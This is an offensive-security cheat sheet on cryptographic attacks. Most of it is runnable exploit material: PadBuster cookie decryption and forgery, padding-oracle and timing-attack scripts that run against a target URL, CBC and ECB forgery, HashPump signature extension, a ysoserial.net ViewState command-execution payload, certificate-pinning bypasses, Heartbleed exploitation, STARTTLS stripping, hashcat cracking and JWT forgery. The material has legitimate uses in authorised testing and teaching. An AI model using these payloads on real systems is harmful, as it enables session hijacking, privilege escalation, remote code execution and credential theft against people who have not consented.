# Cryptographic Attacks

## Summary

Cryptographic vulnerabilities arise from weak algorithms, improper implementations, hardcoded keys, and protocol-level flaws. These attacks target encryption at rest, in transit, and in application logic — from padding oracles in session cookies to SSL/TLS downgrade attacks on the wire.

## Tools

| Tool | Description |
|------|-------------|
| PadBuster | Automated padding oracle exploitation |
| HashPump | Hash length extension attacks |
| testssl.sh | SSL/TLS configuration scanner |
| sslyze | SSL/TLS analysis tool |
| Frida | Dynamic instrumentation for cert pinning bypass |
| objection | Mobile runtime exploration (built on Frida) |
| hashcat | Password hash cracking |
| john | John the Ripper — password cracking |
| CipherScan | SSL/TLS cipher enumeration |
| tlsx | TLS grabber and analyzer |

---

## Padding Oracle Attack

A padding oracle exists when the application reveals whether decrypted ciphertext has valid PKCS#7 padding. This leaks enough information to decrypt (and forge) arbitrary ciphertext without the key.

### Detection

```
# Valid padding → 200 OK
# Invalid padding → 500 Internal Server Error (or different response)

curl -s -o /dev/null -w "%{http_code}" "https://target/api?token=AAAAAAAAAAAA"
# Compare responses for different token values — timing or status code differences indicate an oracle
```

### Exploitation with PadBuster

```bash
# Decrypt a cookie value
padbuster https://target.com/login.php "encrypted_cookie_value" 8 \
  -cookies "auth=encrypted_cookie_value" \
  -encoding 0

# Encrypt a custom plaintext (forge a cookie)
padbuster https://target.com/login.php "encrypted_cookie_value" 8 \
  -cookies "auth=encrypted_cookie_value" \
  -encoding 0 \
  -plaintext "user=admin"

# Using URL-encoded ciphertext (block size 16)
padbuster https://target.com/page "token_value" 16 \
  -encoding 1 \
  -error "Invalid padding"
```

### Manual Padding Oracle (Python)

```python
import requests

def padding_oracle(ciphertext_hex):
    r = requests.get(f"https://target.com/api?data={ciphertext_hex}")
    return r.status_code != 500  # True = valid padding

# Byte-by-byte decryption of last block
block_size = 16
ct = bytes.fromhex("aabbccdd...")
# Modify second-to-last block byte by byte
# When padding is valid, XOR relationship reveals plaintext
for guess in range(256):
    modified = ct[:-block_size-1] + bytes([ct[-block_size-1] ^ guess ^ 0x01]) + ct[-block_size:]
    if padding_oracle(modified.hex()):
        plaintext_byte = guess
        break
```

---

## CBC Bit-Flipping Attack

In CBC mode, flipping a bit in ciphertext block N corrupts block N but flips the corresponding bit in plaintext block N+1. This allows targeted modification of decrypted plaintext.

### Attack Scenario

```
# Original plaintext (block-aligned):
# Block 1: "comment1=cooking"
# Block 2: ";userdata=AAAAAA"
# Block 3: "A;comment2=%20li"

# Goal: change ";userdata=AAAAAA" to ";userdata=;admin"
# Flip bits in Block 1 ciphertext to modify Block 2 plaintext

# XOR calculation:
# Original byte: 'A' (0x41)
# Target byte:   ';' (0x3B)
# Flip mask:     0x41 ^ 0x3B = 0x7A
# Apply: ciphertext[target_position] ^= 0x7A
```

```python
import base64

cookie = base64.b64decode("encrypted_cookie_base64")
cookie = bytearray(cookie)

# Flip byte at position to change 'A' to ';' in next block
# Position depends on block alignment
target_pos = 16 + 5  # adjust to target byte in block 1
cookie[target_pos] ^= ord('A') ^ ord(';')

# Flip another byte: 'A' to '='
cookie[target_pos + 6] ^= ord('A') ^ ord('=')

forged = base64.b64encode(bytes(cookie)).decode()
print(f"Forged cookie: {forged}")
```

---

## ECB Block Reordering

ECB mode encrypts each block independently with the same key. Identical plaintext blocks produce identical ciphertext blocks, enabling block-level manipulation.

### Detection

```bash
# Send repeated data — if ECB, repeated plaintext blocks produce repeated ciphertext blocks
# Input: AAAAAAAAAAAAAAAA (16 'A's repeated)
curl -s "https://target.com/encrypt?data=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" | xxd

# Look for repeated 16-byte patterns in the output
```

### Exploitation: Cut-and-Paste Attack

```python
# Scenario: encrypted profile "email=X&role=user"
# Goal: change role to "admin"

# Step 1: Craft input so "admin" falls in its own block
# "email=AAAAAAAAAAadmin&role=user" (pad email so "admin" aligns)
#  Block 1: email=AAAAAAAAAA
#  Block 2: admin&role=user\x01  ← we want this block
#  Block 3: (padding)

# Step 2: Get a normal encryption with "role=user"
# "email=AAAAAAAAAA&role=user"
#  Block 1: email=AAAAAAAAAA
#  Block 2: &role=user\x06\x06\x06\x06\x06\x06

# Step 3: Replace block 2 of normal with block containing "admin..."
# Rearrange blocks to get "email=AAAAAAAAAA&role=admin..."
```

---

## Hash Length Extension Attack

When an application uses `H(secret || message)` for authentication (MAC), and the hash function uses Merkle-Damgård construction (MD5, SHA1, SHA256), an attacker can append data and compute a valid hash without knowing the secret.

### Vulnerable Pattern

```python
# Server-side:
import hashlib
signature = hashlib.sha256(SECRET + user_data).hexdigest()
# Sent to client: data=user_data&sig=signature

# Attacker can extend: data=user_data\x80\x00...&admin=true&sig=new_valid_sig
```

### Exploitation with HashPump

```bash
# Install
git clone https://github.com/bwall/HashPump && cd HashPump && make

# Usage
hashpump -s "original_signature_hex" \
         -d "original_data" \
         -a "&admin=true" \
         -k 16  # secret key length (brute-force if unknown)

# Output: new signature + new data (with padding bytes)

# Brute-force key length
for len in $(seq 1 32); do
    result=$(hashpump -s "$SIG" -d "$DATA" -a "&admin=true" -k $len)
    new_sig=$(echo "$result" | head -1)
    new_data=$(echo "$result" | tail -1)
    # URL-encode null bytes and send
    response=$(curl -s "https://target.com/api?data=${new_data}&sig=${new_sig}")
    echo "Key length $len: $response"
done
```

### Not Vulnerable

HMAC constructions (`HMAC-SHA256`), SHA-3/Keccak (sponge construction), and truncated hashes are not vulnerable to length extension.

---

## Weak Random Number Generators

### PHP `mt_rand()` / `rand()` Prediction

```bash
# php_mt_seed — recover Mersenne Twister seed from output
# https://github.com/openwall/php_mt_seed
php_mt_seed <observed_value>

# If password reset tokens use mt_rand():
# 1. Request a reset for your own account
# 2. Observe the token
# 3. Recover the seed
# 4. Predict the token for the target account
```

### Java `java.util.Random` Prediction

```python
# java.util.Random uses a 48-bit LCG
# Two consecutive outputs reveal the seed
# seed = (output1 * multiplier + addend) & mask
# Then predict all future outputs
```

### Python `random` Module

```python
# Python's random module uses Mersenne Twister
# 624 consecutive 32-bit outputs fully recover internal state
# Use: https://github.com/icemonster/symbolic_mersenne_cracker
from symbolic_mersenne_cracker import Untwister

ut = Untwister()
for value in observed_outputs:
    ut.submit(value)
seed = ut.get_random()
# Now predict future values
```

---

## Hardcoded / Default Encryption Keys

### Common Locations

```bash
# Search for hardcoded keys in source code
grep -rni "secret_key\|api_key\|encryption_key\|AES_KEY\|DES_KEY" --include="*.py" --include="*.java" --include="*.js" --include="*.go" --include="*.rb" .

# Common default keys in frameworks
# Rails: check config/secrets.yml, config/credentials.yml.enc
# Django: check settings.py SECRET_KEY
# .NET: check web.config machineKey
# Spring: check application.properties/yaml
# JWT: common weak secrets — "secret", "password", "changeme", company name
```

### .NET Machine Key Exploitation

```
# Default or leaked machineKey enables ViewState deserialization RCE
# Tool: ysoserial.net
ysoserial.exe -g TypeConfuseDelegate -f ObjectStateFormatter \
  -o base64 -c "cmd /c whoami" \
  --validationkey="AABBCC..." --validationalg="SHA1" \
  --decryptionkey="DDEEFF..." --decryptionalg="AES"
```

---

## Certificate Pinning Bypass

### Frida (Android/iOS)

```bash
# Universal SSL pinning bypass
frida -U -f com.target.app -l ssl_pinning_bypass.js --no-pause

# Frida script for Android
# https://codeshare.frida.re/@pcipolloni/universal-android-ssl-pinning-bypass-with-frida/
frida -U --codeshare pcipolloni/universal-android-ssl-pinning-bypass-with-frida -f com.target.app
```

### objection (Frida-based)

```bash
# Android
objection -g com.target.app explore
# Inside objection:
android sslpinning disable

# iOS
objection -g com.target.app explore
ios sslpinning disable
```

### Android — Modifying Network Security Config

```xml
<!-- res/xml/network_security_config.xml -->
<network-security-config>
    <base-config>
        <trust-anchors>
            <certificates src="system" />
            <certificates src="user" />
        </trust-anchors>
    </base-config>
</network-security-config>
```

---

## SSL/TLS Protocol Attacks

### Testing with testssl.sh

```bash
# Comprehensive scan
testssl.sh https://target.com

# Specific checks
testssl.sh --vulnerable https://target.com    # Check known vulns
testssl.sh --protocols https://target.com      # Protocol support
testssl.sh --ciphers https://target.com        # Cipher enumeration
```

### BEAST (CVE-2011-3389)

Exploits CBC mode in TLS 1.0 — chosen-plaintext attack on HTTPS cookies. Requires MitM + attacker-controlled content on the page (e.g., JavaScript).

```bash
# Check if vulnerable
testssl.sh --beast https://target.com
# Mitigated by TLS 1.1+ or RC4 preference (RC4 itself is broken)
```

### POODLE (CVE-2014-3566)

Padding oracle in SSLv3 CBC ciphers. Forces downgrade to SSLv3 via MitM, then exploits the padding.

```bash
# Check
nmap --script ssl-poodle -p 443 target.com
testssl.sh --poodle https://target.com
```

### Heartbleed (CVE-2014-0160)

Buffer over-read in OpenSSL's heartbeat extension — leaks up to 64KB of server memory per request (private keys, session tokens, passwords).

```bash
# Check
nmap -p 443 --script ssl-heartbleed target.com

# Exploit
python heartbleed.py target.com -p 443
# Or use Metasploit:
use auxiliary/scanner/ssl/openssl_heartbleed
set RHOSTS target.com
run
```

### CRIME / BREACH

**CRIME**: Exploits TLS-level compression — response size changes reveal secret values byte-by-byte.
**BREACH**: Exploits HTTP-level compression (gzip) — same principle but at the HTTP layer. More practical.

```bash
# Check for CRIME
testssl.sh --crime https://target.com

# BREACH requires:
# 1. HTTP compression enabled
# 2. Secret (CSRF token) reflected in response body
# 3. Attacker can inject content that is compressed alongside the secret
```

### ROBOT (Return Of Bleichenbacher's Oracle Threat)

RSA PKCS#1 v1.5 padding oracle in TLS implementations. Allows decryption of RSA key exchange.

```bash
# Check
python3 robot-detect.py -p 443 target.com
# Or: testssl.sh --robot https://target.com
```

---

## Downgrade Attacks

### STARTTLS Stripping

```bash
# MitM tool that strips STARTTLS from SMTP/IMAP/POP3
# Prevents upgrade to encrypted connection
# Tool: striptls
striptls --listen 0.0.0.0:8025 --remote smtp.target.com:25
```

### TLS Version Downgrade

```bash
# Force connection to older TLS version
openssl s_client -connect target.com:443 -tls1
openssl s_client -connect target.com:443 -ssl3

# Check if server supports downgrade
sslyze --regular target.com
```

---

## Timing-Based Side Channels

### String Comparison Timing

```python
import requests
import time
import string

# Byte-by-byte token recovery via timing
charset = string.ascii_lowercase + string.digits
known = ""

for position in range(32):  # token length
    best_time = 0
    best_char = ""
    for c in charset:
        guess = known + c + "0" * (31 - len(known))
        times = []
        for _ in range(50):  # average multiple requests
            start = time.time()
            requests.get(f"https://target.com/api/verify?token={guess}")
            elapsed = time.time() - start
            times.append(elapsed)
        avg = sum(times) / len(times)
        if avg > best_time:
            best_time = avg
            best_char = c
    known += best_char
    print(f"[+] Position {position}: {known}")
```

### HMAC Timing (Constant-Time Comparison Bypass)

```python
# If the server uses early-return string comparison instead of constant-time:
# hmac.compare_digest(a, b) → safe
# a == b → vulnerable to timing
# Each correct byte adds a small but measurable delay

# Statistical approach: use many samples and look for significant timing differences
# Tools: timing_attack gem (Ruby), time-based-blind-token (Python)
```

---

## Password Hashing Weaknesses

### Identifying Hash Types

```bash
# hashid — identify hash algorithm
hashid '$2b$12$LJ3m4ys3Lg...'     # → bcrypt
hashid '5f4dcc3b5aa765d61d83...'  # → MD5
hashid 'e38ad214943daad1d64c1...'  # → SHA1

# hash-identifier (Kali)
hash-identifier
```

### Cracking with hashcat

```bash
# MD5 (mode 0)
hashcat -m 0 hashes.txt wordlist.txt

# SHA256 (mode 1400)
hashcat -m 1400 hashes.txt wordlist.txt

# bcrypt (mode 3200) — slow by design
hashcat -m 3200 hashes.txt wordlist.txt

# MD5 with salt (mode 10)
hashcat -m 10 "hash:salt" wordlist.txt

# NTLM (mode 1000)
hashcat -m 1000 hashes.txt wordlist.txt

# Rules-based attack
hashcat -m 0 hashes.txt wordlist.txt -r rules/best64.rule
```

### Unsalted Hash Exploitation

```bash
# Unsalted hashes can be looked up in rainbow tables / online databases
# CrackStation, cmd5.org, hashes.org

# Generate rainbow table with rtgen
rtgen md5 loweralpha-numeric 1 7 0 2400 400000 0
rtsort *.rt
rcrack . -h <target_hash>
```

---

## JWT Cryptographic Attacks

> See also: **JWT Attacks** knowledge base entry for comprehensive JWT coverage.

### Algorithm Confusion (RS256 → HS256)

```python
# If server accepts both RS256 and HS256:
# Sign a forged JWT with HS256 using the RSA PUBLIC key as the HMAC secret

import jwt
import json

# Get the server's public key (from /jwks.json, /.well-known/jwks.json, certificate)
public_key = open("public_key.pem").read()

payload = {"sub": "admin", "role": "admin", "iat": 1700000000, "exp": 1800000000}
forged = jwt.encode(payload, public_key, algorithm="HS256")
print(forged)
```

### "none" Algorithm

```python
import base64, json

header = base64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b"=")
payload = base64.urlsafe_b64encode(json.dumps({"sub": "admin", "role": "admin"}).encode()).rstrip(b"=")
forged = header.decode() + "." + payload.decode() + "."
print(forged)
```

---

## References

- [PayloadsAllTheThings - Crypto](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [PadBuster](https://github.com/AonCyberLabs/PadBuster)
- [HashPump](https://github.com/bwall/HashPump)
- [testssl.sh](https://testssl.sh/)
- [Frida](https://frida.re/)
- [OWASP Cryptographic Failures](https://owasp.org/Top10/A02_2021-Cryptographic_Failures/)
- [PortSwigger - Crypto Vulnerabilities](https://portswigger.net/web-security)
- [CryptoHack](https://cryptohack.org/)
